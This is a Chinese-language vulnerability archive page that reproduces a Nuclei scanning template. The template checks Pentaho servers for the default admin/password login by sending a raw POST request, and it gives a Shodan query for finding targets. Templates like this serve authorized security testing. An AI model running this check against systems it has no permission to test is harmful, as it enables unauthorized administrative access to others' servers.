---
title: 'pentaho-default-login: Pentaho Default Login'
cve: ''
severity: 高危
type: ''
vendor: hitachi
product: Pentaho Default Login
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/pentaho/pentaho-default-login.yaml
biupoc_url: https://poc.biu.life/ti/mrdWfgqPDmazG0lESiQVWNdAF1O23NBaqqT8Cy_y0_j0UNfWqJwXqQ4tQtkjmte-r6XHRjjOJui5
references:
- https://s4e.io/tools/pentaho-default-login-scanner
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/pentaho/pentaho-default-login.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/pentaho/pentaho-default-login.yaml
- https://www.exploit-db.com/exploits/51350
- https://infosecwriteups.com/remote-code-execution-in-pentaho-business-server-d5abb6529f73
- https://www.rapid7.com/db/modules/exploit/multi/http/pentaho_business_server_authbypass_and_ssti/
---

# pentaho-default-login: Pentaho Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/mrdWfgqPDmazG0lESiQVWNdAF1O23NBaqqT8Cy_y0_j0UNfWqJwXqQ4tQtkjmte-r6XHRjjOJui5) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Pentaho Default Login
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Pentaho default admin credentials were discovered.

## PoC

```yaml
id: pentaho-default-login

info:
  name: Pentaho Default Login
  author: pussycat0x
  severity: high
  description: Pentaho default admin credentials were discovered.
  reference:
    - https://www.hitachivantara.com/en-us/pdfd/training/pentaho-lesson-1-user-console-overview.pdf
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
  metadata:
    max-request: 1
    shodan-query: pentaho
    product: vantara_pentaho
    vendor: hitachi
  tags: pentaho,default-login,vuln

http:
  - raw:
      - |
        POST /pentaho/j_spring_security_check HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded; charset=UTF-8

        j_username={{user}}&j_password={{pass}}

    attack: pitchfork
    payloads:
      user:
        - admin
      pass:
        - password

    matchers-condition: and
    matchers:
      - type: word
        part: header
        words:
          - 'pentaho/Home'
          - 'JSESSIONID='
        condition: and

      - type: status
        status:
          - 302
# digest: 490a0046304402206144b813c00018ee966cb76c87045507479c3c167048e19a931a55cc1ab919aa0220396895f228aa6436832bc129cedf69ff3349104397104d875f8a1fb359894ca8:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_pentaho-default-login-pentaho-default-login.yaml`](../../pocs/2025/2025_pentaho-default-login-pentaho-default-login.yaml)


## 参考链接

- https://s4e.io/tools/pentaho-default-login-scanner
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/pentaho/pentaho-default-login.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/pentaho/pentaho-default-login.yaml
- https://www.exploit-db.com/exploits/51350
- https://infosecwriteups.com/remote-code-execution-in-pentaho-business-server-d5abb6529f73
- https://www.rapid7.com/db/modules/exploit/multi/http/pentaho_business_server_authbypass_and_ssti/
